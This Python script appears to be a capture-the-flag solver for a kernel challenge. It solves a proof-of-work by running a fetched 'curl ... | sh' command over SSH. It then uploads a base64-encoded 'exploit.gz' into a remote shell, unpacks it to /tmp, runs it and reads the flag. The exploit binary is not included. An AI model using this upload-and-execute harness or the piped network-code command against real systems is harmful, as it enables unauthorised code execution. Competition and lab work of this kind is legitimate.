#!/usr/bin/env python3
import base64
import os
import re
import socket
import subprocess
import sys
import time

HOST, PORT = "REMOTE_HOST", 5002


def recv_until(sock, needle, timeout=120):
    sock.settimeout(1)
    data = bytearray()
    end = time.time() + timeout
    while needle not in data:
        if time.time() > end:
            raise TimeoutError(bytes(data[-2000:]))
        try:
            chunk = sock.recv(65536)
        except socket.timeout:
            continue
        if not chunk:
            raise EOFError(bytes(data[-2000:]))
        data += chunk
        sys.stdout.buffer.write(chunk)
        sys.stdout.buffer.flush()
    return bytes(data)


with socket.create_connection((HOST, PORT)) as s:
    banner = recv_until(s, b"solution: ", 30)
    m = re.search(rb"(curl -sSfL https://pwn\.red/pow \| sh -s [^\r\n]+)", banner)
    if not m:
        raise RuntimeError("could not parse PoW command")
    pow_cmd = m.group(1).decode()
    # The kernel PoW is CPU-heavy; offload it to a faster box over SSH.
    # Set COMPUTE_HOST to an SSH host with curl/sh available, or run pow_cmd locally.
    compute_host = os.environ.get("COMPUTE_HOST", "compute-host")
    print(f"\n[*] solving PoW on {compute_host}...", flush=True)
    solution = subprocess.check_output(
        ["ssh", compute_host, pow_cmd], text=True, timeout=300
    ).strip().splitlines()[-1]
    print("[+] PoW solution:", solution, flush=True)
    s.sendall(solution.encode() + b"\n")

    recv_until(s, b"~ $ ", 60)
    s.sendall(b"stty -echo\n")
    recv_until(s, b"~ $ ", 10)

    payload = base64.b64encode(open("exploit.gz", "rb").read()).decode()
    wrapped = "\n".join(payload[i:i + 76] for i in range(0, len(payload), 76))
    script = (
        "base64 -d > /tmp/e.gz <<'MENFESS_EOF'\n"
        + wrapped
        + "\nMENFESS_EOF\n"
        + "gzip -dc /tmp/e.gz > /tmp/e && chmod +x /tmp/e\n"
    )
    print(f"[*] uploading {len(script)} bytes...", flush=True)
    s.sendall(script.encode())
    recv_until(s, b"~ $ ", 120)
    print("[+] upload complete; running exploit", flush=True)
    s.sendall(b"/tmp/e\n")

    out = recv_until(s, b"COMPFEST", 60)
    # Read the rest of the flag line.
    s.settimeout(2)
    try:
        tail = s.recv(4096)
        sys.stdout.buffer.write(tail)
        sys.stdout.buffer.flush()
    except socket.timeout:
        pass
